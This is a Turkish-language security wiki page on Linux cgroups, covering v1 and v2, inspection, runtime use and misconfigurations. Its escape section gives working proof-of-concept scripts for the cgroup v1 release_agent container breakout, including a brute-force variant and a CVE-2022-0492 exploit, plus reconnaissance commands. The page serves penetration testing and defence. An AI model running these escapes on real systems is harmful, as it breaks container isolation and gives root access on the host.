# cgroups

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Genel bakış

Linux **kontrol grupları** , süreçleri muhasebe, sınırlama, önceliklendirme ve politika uygulama amacıyla bir araya getirmek için kullanılan çekirdek mekanizmasıdır. Ad alanları esas olarak kaynakların görünümünü yalıtmakla ilgiliyse, cgroups daha çok bir süreç kümesinin bu kaynakların **ne kadarını** tüketebileceğini ve bazı durumlarda **hangi kaynak sınıflarıyla** etkileşime girebileceğini düzenler. Kullanıcı doğrudan hiç bakmasa bile kapsayıcılar sürekli cgroups kullanır; çünkü neredeyse her modern çalışma zamanı, çekirdeğe "bu süreçler şu iş yüküne ait ve bunlara uygulanacak kaynak kuralları şunlar" demenin bir yoluna ihtiyaç duyar.

Bu nedenle kapsayıcı motorları yeni bir kapsayıcıyı kendi cgroup alt ağacına yerleştirir. Süreç ağacı buraya yerleştirildiğinde çalışma zamanı belleğe üst sınır koyabilir, PID sayısını sınırlayabilir, CPU kullanımına ağırlık atayabilir, G/Ç'yi düzenleyebilir ve aygıtlara erişimi kısıtlayabilir. Üretim ortamında bu, hem çok kiracılı güvenlik hem de temel operasyonel düzen açısından önemlidir. Anlamlı kaynak denetimleri olmayan bir kapsayıcı belleği tüketebilir, sistemi süreçlerle doldurabilir ya da CPU ve G/Ç'yi tekeline alarak ana makinenin veya komşu iş yüklerinin kararsızlaşmasına yol açabilir.

Güvenlik açısından cgroups iki ayrı nedenle önem taşır. İlk olarak, hatalı veya eksik kaynak sınırları basit hizmet engelleme saldırılarına olanak tanır. İkinci olarak, bazı cgroup özellikleri, özellikle eski **cgroup v1** kurulumlarında, kapsayıcının içinden yazılabilir olduklarında tarihsel olarak güçlü kaçış olanakları yaratmıştır.

## <span class="translation-source-anchor" id="v1-vs-v2"></span>v1 ve v2

Kullanımda olan iki temel cgroup modeli vardır. **cgroup v1** birden çok denetleyici hiyerarşisi sunar ve eski istismar yazıları çoğu zaman buradaki tuhaf ve kimi zaman gereğinden güçlü anlambilim etrafında şekillenir. **cgroup v2** daha birleşik bir hiyerarşi ve genellikle daha temiz bir davranış biçimi sunar. Modern dağıtımlar giderek daha fazla cgroup v2'yi tercih ediyor; ancak karma veya eski ortamlar hâlâ mevcut olduğundan, gerçek sistemleri incelerken her iki model de önemini koruyor.

Bu fark önemlidir; çünkü cgroup v1'de **`release_agent`** özelliğinin kötüye kullanılması gibi en bilinen kapsayıcıdan kaçış öykülerinden bazıları, özellikle eski cgroup davranışlarıyla ilişkilidir. Bir blogda cgroup istismarı görüp bunu düşünmeden yalnızca modern cgroup v2 kullanan bir sisteme uygulayan okur, hedefte gerçekte nelerin mümkün olduğunu yanlış anlayabilir.

## <span class="translation-source-anchor" id="inspection"></span>İnceleme

Mevcut kabuğunuzun nerede bulunduğunu görmenin en hızlı yolu:

```bash
cat /proc/self/cgroup
findmnt -T /sys/fs/cgroup
```

`/proc/self/cgroup` dosyası, geçerli süreçle ilişkili cgroup yollarını gösterir. Modern bir cgroup v2 ana makinesinde genellikle birleşik bir girdi görürsünüz. Eski veya karma ana makinelerde birden çok v1 denetleyici yolu görebilirsiniz. Yolu öğrendikten sonra sınırları ve geçerli kullanımı görmek için `/sys/fs/cgroup` altındaki karşılık gelen dosyaları inceleyebilirsiniz.

cgroup v2 ana makinesinde aşağıdaki komutlar kullanışlıdır:

```bash
ls -l /sys/fs/cgroup
cat /sys/fs/cgroup/cgroup.controllers
cat /sys/fs/cgroup/cgroup.subtree_control
```

Bu dosyalar hangi denetleyicilerin bulunduğunu ve hangilerinin alt cgroup'lara devredildiğini gösterir. Bu devir modeli, çalışma zamanının yalnızca üst hiyerarşinin gerçekten devrettiği cgroup işlevselliği alt kümesini denetleyebildiği rootless ve systemd tarafından yönetilen ortamlarda önem taşır.

## <span class="translation-source-anchor" id="lab"></span>Laboratuvar

Cgroup'ları uygulamada gözlemlemenin bir yolu, bellek sınırı olan bir kapsayıcı çalıştırmaktır:

```bash
docker run --rm -it --memory=256m debian:stable-slim bash
cat /proc/self/cgroup
cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory.limit_in_bytes 2>/dev/null
```

PID sınırı olan bir kapsayıcı da deneyebilirsiniz:

```bash
docker run --rm -it --pids-limit=64 debian:stable-slim bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
```

Bu örnekler kullanışlıdır; çünkü çalışma zamanı bayrağı ile çekirdek dosya arayüzü arasındaki bağlantıyı kurmaya yardımcı olurlar. Çalışma zamanı kuralı sihirli bir şekilde uygulamaz; ilgili cgroup ayarlarını yazar ve ardından çekirdeğin bu ayarları süreç ağacına uygulamasını sağlar.

## <span class="translation-source-anchor" id="runtime-kullanımı"></span><span class="translation-source-anchor" id="runtime-usage"></span>Çalışma Zamanı Kullanımı

Docker, Podman, containerd ve CRI-O, olağan işleyişlerinin bir parçası olarak cgroup'lara güvenir. Aralarındaki farklar genellikle cgroups kullanıp kullanmadıklarıyla değil, **hangi varsayılanları seçtikleri**, **systemd ile nasıl etkileşim kurdukları**, **rootless yetki devrinin nasıl işlediği** ve **yapılandırmanın ne kadarının motor düzeyinde, ne kadarının orkestrasyon düzeyinde denetlendiği** ile ilgilidir.

Kubernetes'te kaynak istekleri ve sınırları eninde sonunda düğümdeki cgroup yapılandırmasına dönüşür. Pod YAML'ından çekirdeğin uygulamasına giden yol kubelet, CRI çalışma zamanı ve OCI çalışma zamanından geçer; ancak kuralı nihayetinde uygulayan çekirdek mekanizması yine cgroup'lardır. Incus/LXC ortamlarında da cgroup'lar yoğun biçimde kullanılır; özellikle sistem kapsayıcıları genellikle daha zengin bir süreç ağacına ve sanal makine benzeri operasyonel beklentilere sahip olduğundan.

## <span class="translation-source-anchor" id="yanlış-yapılandırmalar-ve-breakoutlar"></span><span class="translation-source-anchor" id="misconfigurations-and-breakouts"></span>Yanlış Yapılandırmalar ve Kaçışlar

Cgroup güvenliğiyle ilgili klasik konu, yazılabilir **cgroup v1 `release_agent`** mekanizmasıdır. Bu modelde saldırgan doğru cgroup dosyalarına yazabiliyor, `notify_on_release` özelliğini etkinleştirebiliyor ve `release_agent` içinde tutulan yolu denetleyebiliyorsa, cgroup boşaldığında çekirdek ana makinedeki başlangıç ad alanlarında saldırganın seçtiği bir yolu çalıştırabilir. Eski kaynakların cgroup denetleyicilerinin yazılabilirliğine, bağlama seçeneklerine ve ad alanı/yetki koşullarına bu kadar çok dikkat vermesinin nedeni budur.

`release_agent` kullanılamasa bile cgroup hataları önem taşır. Aşırı geniş cihaz erişimi, ana makine cihazlarını kapsayıcıdan erişilebilir hâle getirebilir. Bellek ve PID sınırlarının olmaması, basit bir kod yürütme olayını ana makinede hizmet reddi saldırısına dönüştürebilir. Rootless senaryolardaki zayıf cgroup yetkilendirmesi de çalışma zamanı kısıtlamayı hiçbir zaman gerçekten uygulayamadığı hâlde savunmacıların kısıtlamanın var olduğunu sanmasına yol açabilir.

### <span class="translation-source-anchor" id="release_agent-background"></span>`release_agent` Arka Planı

`release_agent` tekniği yalnızca **cgroup v1** için geçerlidir. Temel fikir şudur: Bir cgroup'daki son süreç sona erdiğinde ve `notify_on_release=1` ayarı yapıldığında, çekirdek `release_agent` içinde yolu belirtilen programı çalıştırır. Bu yürütme, **ana makinedeki başlangıç ad alanlarında** gerçekleşir; yazılabilir bir `release_agent` değerini kapsayıcıdan kaçış aracına dönüştüren de budur.

Tekniğin işe yaraması için saldırganın genellikle şunlara ihtiyacı vardır:

- yazılabilir bir **cgroup v1** hiyerarşisi
- alt cgroup oluşturma veya kullanma yetkisi
- `notify_on_release` ayarlama yetkisi
- `release_agent` içine bir yol yazma yetkisi
- ana makine açısından çalıştırılabilir bir dosyaya çözümlenen bir yol

### <span class="translation-source-anchor" id="classic-poc"></span>Klasik PoC

Geçmişte kullanılan tek satırlık PoC şöyledir:<sup>[[1]](#references)</sup>

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p "$d/w"
echo 1 > "$d/w/notify_on_release"
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
touch /o
echo "$t/c" > "$d/release_agent"
cat <<'EOF' > /c
#!/bin/sh
ps aux > "$t/o"
EOF
chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"
sleep 1
cat /o
```

Bu PoC, bir yükün yolunu `release_agent` içine yazar, cgroup’un serbest bırakılmasını tetikler ve ardından ana makinede oluşturulan çıktı dosyasını okur.

### <span class="translation-source-anchor" id="okunabilir-adım-adım-açıklama"></span><span class="translation-source-anchor" id="readable-walk-through"></span>Adım Adım Açıklama

Aynı fikri adımlara bölünce anlamak kolaylaşır.<sup>[[1]](#references)</sup>

1. Yazılabilir bir cgroup oluşturup hazırlayın:

```bash
mkdir /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp    # or memory if available in v1
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
```

2. Konteyner dosya sistemine karşılık gelen ana makine yolunu belirleyin:

```bash
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
```

3. Ana makine yolundan görülebilecek bir yük bırakın:

```bash
cat <<'EOF' > /cmd
#!/bin/sh
ps aux > /output
EOF
chmod +x /cmd
```

4. Cgroup’u boşaltarak çalıştırmayı tetikleyin:

```bash
sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /output
```

Bunun sonucunda yük, ana makine tarafında ana makinenin root ayrıcalıklarıyla çalıştırılır. Gerçek bir açıktan yararlanmada yük genellikle bir kanıt dosyası yazar, ters kabuk başlatır veya ana makinenin durumunu değiştirir.

### <span class="translation-source-anchor" id="procpidroot-kullanılan-relative-path-variant"></span><span class="translation-source-anchor" id="relative-path-variant-using-procpidroot"></span>`/proc/<pid>/root` ile Göreli Yol Varyantı

Bazı ortamlarda, konteyner dosya sisteminin ana makinedeki yolu belirgin değildir veya depolama sürücüsü tarafından gizlenmiştir. Bu durumda yük yolu, `/proc/<pid>/root/...` üzerinden ifade edilebilir; burada `<pid>`, mevcut konteynerdeki bir sürece ait ana makine PID’sidir. Göreli yolun kaba kuvvetle bulunması varyantının temeli budur:<sup>[[2]](#references)</sup>

```bash
#!/bin/sh

OUTPUT_DIR="/"
MAX_PID=65535
CGROUP_NAME="xyx"
CGROUP_MOUNT="/tmp/cgrp"
PAYLOAD_NAME="${CGROUP_NAME}_payload.sh"
PAYLOAD_PATH="${OUTPUT_DIR}/${PAYLOAD_NAME}"
OUTPUT_NAME="${CGROUP_NAME}_payload.out"
OUTPUT_PATH="${OUTPUT_DIR}/${OUTPUT_NAME}"

sleep 10000 &

cat > ${PAYLOAD_PATH} << __EOF__
#!/bin/sh
OUTPATH=\$(dirname \$0)/${OUTPUT_NAME}
ps -eaf > \${OUTPATH} 2>&1
__EOF__

chmod a+x ${PAYLOAD_PATH}

mkdir ${CGROUP_MOUNT}
mount -t cgroup -o memory cgroup ${CGROUP_MOUNT}
mkdir ${CGROUP_MOUNT}/${CGROUP_NAME}
echo 1 > ${CGROUP_MOUNT}/${CGROUP_NAME}/notify_on_release

TPID=1
while [ ! -f ${OUTPUT_PATH} ]
do
  if [ $((${TPID} % 100)) -eq 0 ]
  then
    echo "Checking pid ${TPID}"
    if [ ${TPID} -gt ${MAX_PID} ]
    then
      echo "Exiting at ${MAX_PID}"
      exit 1
    fi
  fi
  echo "/proc/${TPID}/root${PAYLOAD_PATH}" > ${CGROUP_MOUNT}/release_agent
  sh -c "echo \$\$ > ${CGROUP_MOUNT}/${CGROUP_NAME}/cgroup.procs"
  TPID=$((${TPID} + 1))
done

sleep 1
cat ${OUTPUT_PATH}
```

Buradaki önemli numara kaba kuvvetin kendisi değil, yol biçimidir: `/proc/<pid>/root/...`, doğrudan ana makine depolama yolu önceden bilinmese bile çekirdeğin ana makine ad alanından konteyner dosya sistemindeki bir dosyanın yolunu çözmesini sağlar.

### <span class="translation-source-anchor" id="cve-2022-0492-variant"></span>CVE-2022-0492 Varyantı

2022’de CVE-2022-0492, cgroup v1’de `release_agent` öğesine yazılırken **ilk** kullanıcı ad alanındaki `CAP_SYS_ADMIN` yetkisinin doğru şekilde denetlenmediğini ortaya çıkardı. Bu durum, savunmasız çekirdeklerde tekniğin kullanılmasını çok daha kolay hâle getirdi; çünkü cgroup hiyerarşisi bağlayabilen bir konteyner süreci, ana makinenin kullanıcı ad alanında önceden ayrıcalık sahibi olmadan `release_agent` öğesine yazabiliyordu.<sup>[[3]](#references)</sup>

Asgari düzeyde istismar:

```bash
apk add --no-cache util-linux
unshare -UrCm sh -c '
  mkdir /tmp/c
  mount -t cgroup -o memory none /tmp/c
  echo 1 > /tmp/c/notify_on_release
  echo /proc/self/exe > /tmp/c/release_agent
  (sleep 1; echo 0 > /tmp/c/cgroup.procs) &
  while true; do sleep 1; done
'
```

Güvenlik açığı bulunan bir çekirdekte ana makine, `/proc/self/exe` dosyasını ana makine kök ayrıcalıklarıyla çalıştırır.

Pratikte kötüye kullanım olasılığını değerlendirmek için önce ortamda hâlâ yazılabilir cgroup v1 yolları veya tehlikeli aygıt erişimi olup olmadığını kontrol edin:

```bash
mount | grep cgroup
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null -exec ls -l {} \;
find /sys/fs/cgroup -maxdepth 3 -writable 2>/dev/null | head -n 50
ls -l /dev | head -n 50
```

`release_agent` mevcut ve yazılabilir durumdaysa, eski tip kaçış olasılığının bulunduğu bir ortamdasınız demektir:

```bash
find /sys/fs/cgroup -maxdepth 3 -name notify_on_release 2>/dev/null
find /sys/fs/cgroup -maxdepth 3 -name cgroup.procs 2>/dev/null | head
```

Cgroup yolu tek başına kaçış sağlamıyorsa, sıradaki pratik kullanım genellikle hizmet reddi veya keşif olur:

```bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
cat /sys/fs/cgroup/memory.max 2>/dev/null
cat /sys/fs/cgroup/cpu.max 2>/dev/null
```

Bu komutlar, iş yükünün çatal bombası başlatmaya, yoğun biçimde bellek tüketmeye veya yazılabilir eski bir cgroup arayüzünü kötüye kullanmaya elverişli olup olmadığını hızla gösterir.

## <span class="translation-source-anchor" id="checks"></span>Kontroller

Bir hedefi incelerken cgroup kontrollerinin amacı, hangi cgroup modelinin kullanıldığını, kapsayıcının yazılabilir denetleyici yollarını görüp görmediğini ve `release_agent` gibi eski kaçış mekanizmalarının geçerli olup olmadığını öğrenmektir.

```bash
cat /proc/self/cgroup                                      # Current process cgroup placement
mount | grep cgroup                                        # cgroup v1/v2 mounts and mount options
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null   # Legacy v1 breakout primitive
cat /proc/1/cgroup                                         # Compare with PID 1 / host-side process layout
```

Burada dikkat edilmesi gerekenler:

- `mount | grep cgroup` çıktısında **cgroup v1** görünüyorsa, eski kaçış yöntemlerini anlatan kaynaklar daha fazla önem kazanır.
- `release_agent` mevcut ve erişilebilir durumdaysa, bu konu derinlemesine incelenmeye değer.
- Görülebilen cgroup hiyerarşisi yazılabiliyorsa ve kapsayıcıda güçlü yetenekler de varsa, ortam çok daha yakından incelenmelidir.

**cgroup v1**, yazılabilir denetleyici bağlamaları ve güçlü yeteneklere ya da zayıf seccomp/AppArmor korumasına sahip bir kapsayıcıyla karşılaşırsanız, bu bileşim dikkatle incelenmelidir. cgroups genellikle sıkıcı bir kaynak yönetimi konusu olarak görülür; ancak tarihsel olarak, “kaynak denetimi” ile “ana makine üzerinde etki” arasındaki sınırın varsayıldığı kadar net olmaması nedeniyle, en öğretici kapsayıcı kaçış zincirlerinden bazılarının parçası olmuştur.

## <span class="translation-source-anchor" id="runtime-varsayılanları"></span><span class="translation-source-anchor" id="runtime-defaults"></span>Çalışma Zamanı Varsayılanları

| Çalışma zamanı / platform | Varsayılan durum | Varsayılan davranış | Yaygın manuel zayıflatma yöntemleri |
| --- | --- | --- | --- |
| Docker Engine | Varsayılan olarak etkin | Kapsayıcılar otomatik olarak cgroup'lara yerleştirilir; bayraklarla ayarlanmadıkları sürece kaynak sınırları isteğe bağlıdır. | `--memory`, `--pids-limit`, `--cpus`, `--blkio-weight` seçeneklerini belirtmemek; `--device`; `--privileged` |
| Podman | Varsayılan olarak etkin | `--cgroups=enabled` varsayılandır; cgroup ad alanı varsayılanları cgroup sürümüne göre değişir (cgroup v2'de `private`, bazı cgroup v1 kurulumlarında `host`) | `--cgroups=disabled`, `--cgroupns=host`, gevşetilmiş aygıt erişimi, `--privileged` |
| Kubernetes | Çalışma zamanı tarafından varsayılan olarak etkinleştirilir | Pod'lar ve kapsayıcılar, düğümün çalışma zamanı tarafından cgroup'lara yerleştirilir; ayrıntılı kaynak denetimi `resources.requests` / `resources.limits` ayarlarına bağlıdır | Kaynak isteklerinin/sınırlarının belirtilmemesi, ayrıcalıklı aygıt erişimi, ana makine düzeyindeki çalışma zamanı yanlış yapılandırması |
| containerd / CRI-O | Varsayılan olarak etkin | cgroup'lar normal yaşam döngüsü yönetiminin bir parçasıdır | Aygıt denetimlerini gevşeten veya eski, yazılabilir cgroup v1 arayüzlerini kullanıma açan doğrudan çalışma zamanı yapılandırmaları |

Önemli ayrım şudur: **cgroup'ların varlığı** genellikle varsayılandır; **kullanışlı kaynak kısıtlamaları** ise açıkça yapılandırılmadıkça genellikle isteğe bağlıdır.

## <span class="translation-source-anchor" id="referanslar"></span><span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Docker kapsayıcı kaçışlarını anlama](https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/)
- [2] [Ayrıcalıklı Kapsayıcıdan Kaçış - Control Groups release_agent](https://blog.ajxchapman.com/posts/2020/11/19/privileged-container-escape.html)
- [3] [Cgroup'ları Etkileyen Yeni Linux Güvenlik Açığı CVE-2022-0492: Kapsayıcılar Kaçabilir mi?](https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups/)

{{#include ../../../../banners/hacktricks-training.md}}
